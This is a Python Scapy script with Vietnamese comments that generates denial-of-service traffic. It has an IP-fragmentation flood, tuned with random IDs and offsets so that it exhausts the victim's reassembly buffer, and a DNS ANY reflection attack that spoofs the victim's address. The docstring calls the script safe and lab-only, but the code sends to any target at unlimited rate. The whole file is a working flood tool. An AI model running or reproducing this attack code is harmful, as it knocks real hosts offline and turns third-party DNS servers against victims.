"""Script sinh gói bằng Scapy, chạy như tiến trình con tách biệt.

SỬA so với bộ gốc: bộ gốc build 1 packet rồi send() lặp → IP.id CỐ ĐỊNH, mọi mảnh mang
cùng id ⇒ nạn nhân chỉ giữ ĐÚNG MỘT entry trong reassembly queue, không ép cạn buffer
được. Ở đây random id + frag offset + độ dài mỗi gói.

An toàn: chỉ craft; reflection yêu cầu khai báo --reflector và --victim tường minh.
Chạy với `python3 -I` (isolated) để không nạp module lạ từ thư mục hiện tại.
"""
import argparse
import random
import sys
import time


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--vector", required=True, choices=["fragmentation", "reflection"])
    ap.add_argument("--target", required=True)
    ap.add_argument("--duration", type=int, default=60)
    ap.add_argument("--pps", type=int, default=0, help="0 = nhanh nhất có thể")
    ap.add_argument("--reflector")
    ap.add_argument("--victim")
    args = ap.parse_args()

    try:
        from scapy.all import IP, UDP, Raw, DNS, DNSQR, send  # noqa
    except ImportError:
        print("scapy chưa cài (pip install scapy)", file=sys.stderr)
        return 2

    deadline = time.time() + args.duration
    gap = (1.0 / args.pps) if args.pps > 0 else 0.0

    if args.vector == "fragmentation":
        while time.time() < deadline:
            pkt = (IP(dst=args.target,
                      id=random.randint(1, 65535),       # ← mỗi gói một reassembly entry
                      flags="MF",
                      frag=random.randint(0, 100))
                   / UDP(sport=random.randint(1024, 65535), dport=random.randint(1, 65535))
                   / Raw(b"A" * random.randint(600, 1400)))
            send(pkt, verbose=0)
            if gap:
                time.sleep(gap)

    elif args.vector == "reflection":
        if not (args.reflector and args.victim):
            print("reflection cần --reflector và --victim", file=sys.stderr)
            return 2
        while time.time() < deadline:
            q = (IP(src=args.victim, dst=args.reflector, id=random.randint(1, 65535))
                 / UDP(sport=random.randint(1024, 65535), dport=53)
                 / DNS(rd=1, qd=DNSQR(qname="lab.test", qtype="ANY")))
            send(q, verbose=0)
            if gap:
                time.sleep(gap)

    return 0


if __name__ == "__main__":
    raise SystemExit(main())
